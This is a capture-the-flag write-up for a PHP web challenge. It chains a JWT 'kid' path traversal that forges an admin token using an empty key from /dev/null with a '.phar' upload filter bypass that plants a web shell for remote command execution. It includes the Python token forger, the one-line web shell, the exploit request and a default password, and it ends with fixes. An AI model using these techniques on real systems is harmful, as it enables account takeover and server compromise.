# y — writeup

> Spoilers. Full flag in `challenge.yml`.

Two bugs chained: a JWT `kid` path traversal to forge an admin token, then an
upload filter bypass via `.phar` for RCE.

## Bug 1 — JWT `kid` path traversal

The token's `kid` header is used directly as a file path to pick the signing
key, with no sanitization:

```php
$SECRET_DIR = '/app/keys/';
$kid = $header['kid'] ?? 'keys/default.key';
$secret = @file_get_contents($SECRET_DIR . $kid);   // <-- traversal
if ($secret === false) return false;                 // key file must exist
$expected = b64url_encode(hash_hmac('sha256', "$parts[0].$parts[1]", $secret, true));
```

If we point `kid` at a file whose contents we know, we can compute a valid
HMAC ourselves. The easiest "known contents" is an **empty** file that still
exists, e.g. `/proc/self/environ`? no — simplest is a file guaranteed empty on
read like `/dev/null`:

```
kid = ../../../../../../dev/null   →  secret = ""   (file_get_contents returns "")
```

Now forge a token signed with an empty key and `role: admin`:

```python
import base64, hmac, hashlib, json

def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

header  = {"typ":"JWT","alg":"HS256","kid":"../../../../../../dev/null"}
payload = {"username":"pwn","email":"pwn@phar.com","role":"admin","iat":1700000000}

h = b64(json.dumps(header,separators=(',',':')).encode())
p = b64(json.dumps(payload,separators=(',',':')).encode())
sig = b64(hmac.new(b"", h+b"."+p, hashlib.sha256).digest())
token = (h+b"."+p+b"."+sig).decode()
print(token)
```

Set it as the `token` cookie. `is_admin()` now returns true, unlocking
`?page=profile` (the admin panel). You don't even need the default-password
login path (`tanto@phar.com : PHAR190206`) — that's there as a softer intro.

## Bug 2 — upload filter bypass → RCE

The profile avatar upload blocks a list of PHP extensions:

```php
$blocked = ['php','php2','php3','php4','php5','php6','php7','phps','pht','phtml','phpt'];
if (in_array($ext, $blocked, true)) { /* WAF: Forbidden */ }
else { move_uploaded_file($f['tmp_name'], __DIR__.'/uploads/'.$name); }
```

`.phar` is **not** in the list, and the Docker image enables:

```apache
<FilesMatch "\.phar$">
    SetHandler application/x-httpd-php
</FilesMatch>
```

So upload a web shell named `shell.phar`:

```php
<?php system($_GET['c']); ?>
```

Then execute:

```
GET /uploads/shell.phar?c=cat+/flag_0203cc75753ab94a5b7d4cc1ddf8b65d.txt
```

## Fix

- Don't use attacker-controlled `kid` as a filesystem path; map it through an
  allow-list of key IDs. Reject `alg`/key confusion.
- Upload: validate with an allow-list of extensions and verify content type;
  don't map extra handlers like `.phar` to PHP on a world-writable upload dir;
  store uploads outside the web root.
